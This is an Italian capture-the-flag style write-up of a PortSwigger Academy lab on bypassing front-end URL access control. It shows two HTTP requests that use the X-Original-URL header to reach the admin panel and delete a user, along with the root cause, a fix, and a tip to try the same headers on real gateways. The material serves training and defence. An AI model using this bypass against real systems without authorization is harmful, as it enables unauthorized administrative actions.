# Lab 10 — Controllo d'accesso basato su URL aggirabile

![Status: Solved](../assets/badges/Status-Solved.svg)
![Platform: PortSwigger Academy](../assets/badges/Platform-PortSwigger_Academy.svg)
![Category: Access Control](../assets/badges/Category-access-control.svg)
![Difficulty: Practitioner](../assets/badges/Difficulty-Practitioner.svg)

**Italiano** · [English](../en/access-control/10-url-based-access-control-can-be-circumvented.md) · [Indice del modulo](README.md) · [Indice generale](../README.md) · [Cheatsheet](../cheatsheets/)

| Campo | Dettaglio |
| :--- | :--- |
| **Stato** | Completato |
| **Livello** | Practitioner |
| **Tempo effettivo** | **6–8 min** (dopo studio teoria front/back-end) |
| **Note sessione** | Primo Practitioner: attenzione a query string fuori header |
| **Strumento** | Burp Suite (Repeater) |
| **Classe** | URL-Based Access Control Bypass (CWE-284, CWE-436) |

## Sintesi

Il front-end bloccava `/admin` guardando solo la prima riga della richiesta,
ma il back-end dava retta all'header `X-Original-URL`. Con `GET
/?username=carlos` e `X-Original-URL: /admin/delete` ho eliminato `carlos`.

## Meccanismo e Attacco

- **Osservazione:** `/admin` diretto veniva bloccato. Con `GET /` e `X-Original-URL: /admin`
  invece arrivava l'HTML del pannello, e lì ho trovato
  `/admin/delete?username=carlos`.
- **Setup:** I parametri della query string (es. `?username=carlos`) vanno sempre
  inseriti nella **prima riga della richiesta HTTP** (`GET /?username=carlos
  HTTP/2`), lasciando dentro l'header `X-Original-URL` esclusivamente il
  percorso (`path`).

~~~text
# 1. Verifica bypass lettura pannello admin
GET / HTTP/2
X-Original-URL: /admin                 -> HTML pannello admin

# 2. Azione finale (query string su request line)
GET /?username=carlos HTTP/2
X-Original-URL: /admin/delete          -> eliminazione carlos
~~~

- **Nota:** Essendo il primo laboratorio di livello *Practitioner*, mi sono preso del
  tempo per leggere e prendere mano con i concetti nuovi (architettura a due
  livelli front-end/back-end) e con la sintassi corretta degli header HTTP
  in Burp Repeater (evitando virgolette o testo HTML residuo).

## Root Cause & Fix

- **Causa:** il controllo lo faceva solo il front-end, mentre il back-end accettava
  `X-Original-URL` da chiunque e cambiava pagina.
- **Fix:** controllare i permessi anche sul back-end e far togliere al reverse proxy
  gli header come `X-Original-URL` e `X-Rewrite-URL` che arrivano da fuori.

## Riflesso su SaaS B2B

> [!IMPORTANT]
> Se davanti all'app c'è un gateway o un reverse proxy che blocca una
> pagina, provo `X-Original-URL` e `X-Rewrite-URL`: se il controllo sta solo
> lì, si salta.
